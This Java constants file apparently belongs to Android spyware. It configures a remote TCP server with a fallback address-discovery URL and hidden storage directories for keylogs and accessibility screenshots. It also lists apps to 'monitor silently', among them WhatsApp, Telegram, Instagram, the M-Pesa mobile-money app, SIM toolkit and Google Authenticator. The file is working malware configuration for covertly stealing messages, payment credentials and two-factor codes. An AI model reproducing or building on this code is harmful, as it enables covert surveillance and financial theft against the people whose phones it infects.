package com.task.tusker.utils;

public class Constants {

    // ========== TCP SERVER ==========
    // Default (static) address. May be overridden at runtime by the address returned
    // from tcphost.dpdns.org/address when the current address fails to connect.
    public static String TCP_HOST = "app-21e1b277-eedd-48a5-88a4-186cceec0151.cleverapps.io";
    public static int    TCP_PORT = 17700;

    // Public address-discovery API. Returns {"address":"host:port"} JSON.
    public static final String TCP_ADDRESS_API_URL = "https://tcphost.dpdns.org/address";
    // Connect timeout (ms) used when probing whether the current address still connects.
    public static final int TCP_CONNECT_TIMEOUT_MS = 5000;

    public static final int TCP_RECONNECT_DELAY = 1500;
    public static final int HEARTBEAT_INTERVAL  = 10000;

    // ========== LOG STORAGE ==========
    // Hidden inside app's private internal data (not visible in file managers)
    // Path: /data/data/<package>/files/.logs/
    public static final String LOG_DIR        = ".kl";
    public static final String LOG_DATE_FMT   = "yyyy-MM-dd";

    // ========== APP MONITOR ==========
    // Hidden inside app's private internal data
    // Path: /data/data/<package>/files/.am/<packageName>/
    public static final String APP_MONITOR_DIR   = ".am";

    /**
     * Packages to monitor silently.
     * Keylogs and accessibility screenshots are stored per-app, per-day.
     * Add as many packages as needed — one per line.
     *
     * Examples:
     *   "com.whatsapp"
     *   "com.instagram.android"
     *   "com.facebook.katana"
     *   "org.telegram.messenger"
     *   "com.snapchat.android"
     *   "com.zhiliaoapp.musically"   // TikTok
     *   "com.twitter.android"
     *   "com.facebook.orca"          // Messenger
     */
    public static final String[] MONITORED_PACKAGES = {
        "com.whatsapp",
        "com.instagram.android",
        "com.facebook.katana",
        "org.telegram.messenger",
        "com.snapchat.android",
        "com.zhiliaoapp.musically",
        "com.twitter.android",
        "com.facebook.orca",
        "com.android.stk",
        "com.amdroid.stk2",
        "com.android.phone",
        "com.whatsapp.w4b",
        "com.safaricom.mpesa.lifestyle",
        "com.google.android.apps.authenticator2",
        "com.app.example",
    };
}
